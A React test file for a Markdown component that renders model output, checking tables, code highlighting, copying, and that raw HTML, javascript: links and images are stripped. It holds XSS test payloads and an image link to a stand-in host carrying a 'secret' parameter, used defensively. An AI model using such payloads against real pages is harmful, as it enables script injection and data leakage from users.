import { render, screen } from '@testing-library/react'
import userEvent from '@testing-library/user-event'
import { Markdown } from './Markdown'

describe('Markdown', () => {
  it('renders GFM tables and highlighted code with a language label', () => {
    const { container } = render(<Markdown text={'| a | b |\n|---|---|\n| 1 | 2 |\n\n```python\nprint("hi")\n```'} />)
    expect(screen.getByRole('table')).toBeInTheDocument()
    expect(screen.getByText('python')).toBeInTheDocument()
    expect(container.querySelector('code.hljs')).not.toBeNull()
  })

  it('never renders raw HTML from the model', () => {
    const { container } = render(<Markdown text={'<script>alert(1)</script><img src=x onerror="alert(1)"><b>bold</b>'} />)
    expect(container.querySelector('script')).toBeNull()
    expect(container.querySelector('img')).toBeNull()
    expect(container.querySelector('b')).toBeNull()
  })

  it('drops javascript: links and opens safe links in a new tab', () => {
    render(<Markdown text={'[bad](javascript:alert(1)) and [good](https://example.com)'} />)
    const good = screen.getByRole('link', { name: 'good' })
    expect(good).toHaveAttribute('target', '_blank')
    expect(good.getAttribute('rel')).toContain('noopener')
    const bad = screen.queryByRole('link', { name: 'bad' })
    expect(bad?.getAttribute('href') ?? '').not.toContain('javascript')
  })

  it('does not load images (they could leak data to third parties)', () => {
    const { container } = render(<Markdown text={'![tracker](https://evil.example/pixel.png?d=secret)'} />)
    expect(container.querySelector('img')).toBeNull()
    expect(screen.getByText(/image: tracker/)).toBeInTheDocument()
  })

  it('copies code without the language label', async () => {
    const writeText = vi.fn().mockResolvedValue(undefined)
    Object.defineProperty(navigator, 'clipboard', { value: { writeText }, configurable: true })
    render(<Markdown text={'```js\nconst a = 1\n```'} />)
    await userEvent.click(screen.getByRole('button', { name: /copy js code/i }))
    expect(writeText).toHaveBeenCalledWith('const a = 1')
    expect(await screen.findByRole('button', { name: 'Copied' })).toBeInTheDocument()
  })
})
